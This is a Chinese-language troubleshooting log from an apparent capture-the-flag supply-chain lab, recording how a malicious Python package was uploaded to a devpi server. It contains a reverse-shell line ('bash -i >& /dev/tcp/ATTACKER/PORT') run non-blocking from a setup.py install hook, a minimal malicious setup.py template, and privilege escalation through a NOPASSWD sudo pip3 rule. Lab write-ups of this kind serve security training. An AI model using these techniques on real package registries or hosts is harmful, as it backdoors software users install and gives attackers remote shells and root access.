# SupplyChain Lab 解題踩坑紀錄

> 目的：記錄本次解題過程中遇到的所有問題與解法，避免未來重蹈覆轍。

---

## 1. pip 安裝的工具找不到指令

**問題**：`pip install twine` 和 `pip install devpi-client` 安裝成功後，直接打 `twine` 或 `devpi` 顯示 `command not found`。

**原因**：Kali 的 pip 安裝到 `~/.local/bin`，而該路徑可能不在 `$PATH` 中；或者系統 Python 被 PEP 668 管理，pip 安裝的腳本未正確建立。

**解法**：一律使用 `python -m <module>` 呼叫：

```bash
# 不要這樣
twine upload ...
devpi use ...

# 要這樣
python -m twine upload ...
python -m devpi use ...
```

**規則**：pip 安裝完任何工具後，預設用 `python -m` 呼叫，不要假設指令存在於 PATH。

---

## 2. devpi URL Rewrite 導致 Connection Refused

**問題**：`python -m devpi use http://TARGET:3141` 後，devpi client 把所有後續請求導向 `localhost:3141`，Kali 本機沒有跑 devpi server，所以全部 Connection Refused。

**原因**：devpi server 在 API response 中回傳 `http://localhost:3141/` 作為 base URL，client 會跟隨這個 URL。這是 devpi 的設計行為，當 server 認為自己跑在 localhost 時會這樣回應。

**解法**：用 `socat` 做 port forward，讓 `localhost:3141` 真的通到 target：

```bash
socat TCP-LISTEN:3141,fork TCP:<TARGET_IP>:3141 &
python -m devpi use http://localhost:3141
```

**規則**：遇到任何服務會改寫 URL 為 localhost 的情況，第一反應就是用 socat / ssh tunnel 做 port forward，不要浪費時間嘗試各種 HTTP header 或 curl 繞過。

---

## 3. devpi 登入 API 要用 JSON，不是 form data

**問題**：`curl -X POST http://TARGET:3141/+login -d 'user=root&password='` 回傳 `400 Bad Request: could not decode json`。

**原因**：devpi 的 login endpoint 只接受 JSON body，不接受 form-encoded data。

**解法**：

```bash
# 不要這樣
curl -X POST http://TARGET:3141/+login -d 'user=novatech&password='

# 要這樣
curl -X POST http://TARGET:3141/+login \
  -H "Content-Type: application/json" \
  -d '{"user":"novatech","password":""}'
```

**規則**：遇到 API 回 400/decode error 時，先確認 Content-Type 和 body 格式，不要假設所有 API 都吃 form data。

---

## 4. twine 上傳到 devpi 認證失敗 (401/403)

**問題**：
- `twine upload -u root` → 403 Forbidden
- `twine upload -u novatech` → 401 Unauthorized
- `curl -H 'X-Devpi-Auth: ...'` → 401 Unauthorized

**原因**：
- 403：`acl_upload` 只允許 `novatech` 帳號，root 沒有上傳權限
- 401：twine 使用 HTTP Basic Auth，devpi 使用自己的 token-based session auth，兩者不相容
- curl 的 X-Devpi-Auth header 格式也跟 devpi 內部使用的不一致

**解法**：不要嘗試用 twine 或 curl 上傳到 devpi。直接用 devpi client（`python -m devpi`）管理認證和上傳，它會自動處理 session token。

```bash
python -m devpi login novatech --password=""
python -m devpi upload
```

**規則**：devpi 有自己的認證機制，不是標準的 HTTP Basic Auth。上傳到 devpi 就用 devpi client，不要試圖用 twine 或 curl 繞道。

---

## 5. Reverse Shell 連上後立刻斷開

**問題**：第一版 setup.py 使用 `os.system('bash -c "bash -i >& /dev/tcp/..."')`，shell 連上後幾秒就斷了。

**原因**：`os.system()` 是同步阻塞呼叫。reverse shell 的 bash 程序是 install 程序的子程序，當 pip install 結束（或 cron job timeout），整個程序樹被 kill，shell 就斷了。

**解法**：使用非阻塞方式啟動 reverse shell：

```python
# 方法 A：subprocess.Popen（推薦，最簡單）
subprocess.Popen(
    ["bash", "-c", "bash -i >& /dev/tcp/ATTACKER/PORT 0>&1"],
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL
)

# 方法 B：threading（較複雜但穩定）
t = threading.Thread(target=reverse_shell, daemon=True)
t.start()
t.join()
```

**規則**：在 setup.py 的 install hook 中放 reverse shell 時，永遠用 `subprocess.Popen`（非阻塞），不要用 `os.system()`（阻塞）。

---

## 6. 指令換行導致 shell 解析錯誤

**問題**：複製多行指令到 Kali terminal 時，長指令被斷行，導致 shell 把每一行當成獨立指令執行。例如：

```
python -m twine upload --repository-url
http://192.168.71.182:3141/novatech/stable/ dist/*
--skip-existing
```

被解析為三個獨立指令，第二行被當成路徑，第三行被當成 command。

**解法**：
1. 確保長指令在同一行，不要換行
2. 如果必須換行，使用反斜線 `\` 續行
3. 將指令寫入 `.txt` 或 `.sh` 檔案讓使用者複製

**規則**：給使用者的指令如果超過一行，寫進檔案（cmd.txt）讓使用者直接複製，不要期望使用者自己合併多行指令。

---

## 7. setup.py 複製到 Kali 時內容損壞

**問題**：在 Windows 上編輯的 setup.py 傳到 Kali 後出現 `IndentationError: unexpected indent`。

**原因**：檔案傳輸過程中（可能是手動複製貼上）內容被截斷或縮排被破壞。

**解法**：用 `cat > file << 'EOF'` heredoc 在 Kali 上直接重建檔案：

```bash
cat > /home/kali/novatech-datautils/setup.py << 'EOF'
from setuptools import setup
...完整內容...
EOF
```

**規則**：
- Python 檔案不要手動複製貼上到 terminal，用 heredoc 或 `scp` 傳輸
- 建立檔案後一律用 `cat <filename>` 確認內容正確
- heredoc 的 delimiter 要用 `'EOF'`（加引號），避免 shell 展開 `$` 變數

---

## 8. `python -m build` 在 Kali 上失敗

**問題**：`python -m devpi upload` 內部呼叫 `python -m build`，在隔離的 venv 中 build 時 setup.py import 失敗。

**原因**：`python -m build` 會建立一個全新的隔離 venv 來打包，但 setup.py 中的 `import socket, threading` 等在隔離環境中可能有相容性問題。

**解法**：先用傳統的 `setup.py sdist` 手動打包，再用 `devpi upload --from-dir dist` 上傳已打包的檔案：

```bash
python setup.py sdist                    # 打包到 dist/
python -m devpi upload --from-dir dist   # 從 dist/ 目錄上傳
```

**規則**：如果 `python -m build` 或 `devpi upload`（自動 build）失敗，改用 `setup.py sdist` + `devpi upload --from-dir dist` 兩步走。

---

## 9. twine 的 `--skip-existing` 不被 devpi 支援

**問題**：`twine upload --skip-existing` 回傳 `UnsupportedConfiguration: The configured repository does not have support for --skip-existing`。

**原因**：`--skip-existing` 依賴 PyPI 回傳特定的 HTTP status code (409/400)，devpi 不回傳這些 code。

**解法**：直接拿掉 `--skip-existing`，或者乾脆不用 twine。

**規則**：devpi 不是 PyPI，不要假設 PyPI 的 twine 參數都能用在 devpi 上。

---

## 10. `sudo pip` vs `sudo /usr/bin/pip3`

**問題**：`sudo pip` 要求密碼，但 `sudo -l` 顯示的是 `(root) NOPASSWD: /usr/bin/pip3`。

**原因**：sudoers 設定是精確匹配完整路徑 `/usr/bin/pip3`，`pip` 和 `pip3` 是不同的指令（或 symlink），不在允許清單中。

**解法**：嚴格按照 `sudo -l` 顯示的完整路徑執行：

```bash
# 不要這樣
sudo pip install ...
sudo pip3 install ...

# 要這樣
sudo /usr/bin/pip3 install ...
```

**規則**：sudo 提權時，一律使用 `sudo -l` 顯示的**完整絕對路徑**，不要用 alias 或簡寫。

---

## 11. PEP 668 — `--break-system-packages`

**問題**：Ubuntu 22.04+ 上 `sudo pip3 install` 被拒絕，提示使用 virtual environment。

**原因**：PEP 668 標記系統 Python 為 `externally-managed-environment`，禁止直接安裝套件到系統環境。

**解法**：加上 `--break-system-packages` flag：

```bash
sudo /usr/bin/pip3 install --break-system-packages "$TF"
```

**規則**：在現代 Debian/Ubuntu 系統上用 pip 安裝（特別是 sudo pip），預設加上 `--break-system-packages`。

---

## 12. pip install 本地目錄時需要完整的 setup()

**問題**：`sudo pip3 install $TF` 回傳 `ERROR: No .egg-info directory found`。

**原因**：setup.py 中只有 reverse shell 的 `os.system()` 呼叫，沒有合法的 `setup()` 函數呼叫，pip 無法解析 metadata。

**解法**：確保 setup.py 包含最小的 `setup()` 呼叫：

```python
from setuptools import setup
import os

os.system("...")           # payload
setup(name="pwn", version="0.1")  # 必須有這行
```

**規則**：惡意 setup.py 不管多簡單，都必須包含 `setup(name=..., version=...)` 呼叫，否則 pip 無法處理。

---

## 速查表：常見錯誤 → 正確做法

| 錯誤 | 正確 |
|------|------|
| `twine`（command not found） | `python -m twine` |
| `devpi use http://TARGET:3141` | `socat` + `devpi use http://localhost:3141` |
| `twine upload` 到 devpi | `python -m devpi upload` |
| `os.system()` reverse shell | `subprocess.Popen()` |
| `sudo pip` | `sudo /usr/bin/pip3`（看 `sudo -l` 完整路徑） |
| `pip3 install` (Ubuntu 22.04+) | `pip3 install --break-system-packages` |
| 複製貼上多行指令 | 寫入 cmd.txt 或用 heredoc |
| setup.py 只有 payload | 必須包含 `setup(name=..., version=...)` |
| `curl -d 'key=val'` 打 devpi API | `curl -H 'Content-Type: application/json' -d '{...}'` |
| `--skip-existing` on devpi | 拿掉，devpi 不支援 |
